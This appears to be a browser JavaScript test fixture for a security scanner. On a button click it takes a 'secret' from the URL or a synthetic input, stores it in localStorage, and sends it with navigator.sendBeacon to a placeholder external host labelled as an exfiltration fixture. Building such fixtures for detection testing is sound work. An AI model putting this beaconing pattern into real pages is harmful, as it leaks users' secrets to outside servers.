const input = document.querySelector('#case-input')
const output = document.querySelector('#output')
const evidence = document.querySelector('#evidence')

input.value = "ptk-runtime-evidence"

document.querySelector('#run-case').addEventListener('click', async () => {
  evidence.dataset.state = 'running'
  evidence.textContent = 'Running…'
  try {
    if (new URLSearchParams(location.search).get('mode') === 'external') { const params = new URLSearchParams(location.search);
    const secret = params.get('secret') || input.value;
    localStorage.setItem('ptkAtomicSessionForExternalRequest', secret);
    const selected = localStorage.getItem('ptkAtomicSessionForExternalRequest');
    const target = new URL('https://example.invalid/ptk-exfil-fixture');
    navigator.sendBeacon(target.href, selected);
    output.textContent = secret;
    evidence.textContent = 'Selected synthetic secret reached the external request API'; } else { navigator.sendBeacon(new URL(location.pathname + '?ptk=' + encodeURIComponent(input.value), location.href).href, input.value);
    evidence.textContent = 'Value sent through beacon'; }
    evidence.dataset.state = 'complete'
  } catch (error) {
    evidence.dataset.state = 'boundary'
    evidence.textContent = 'Operation failed: ' + error.name + ': ' + error.message
  }
})
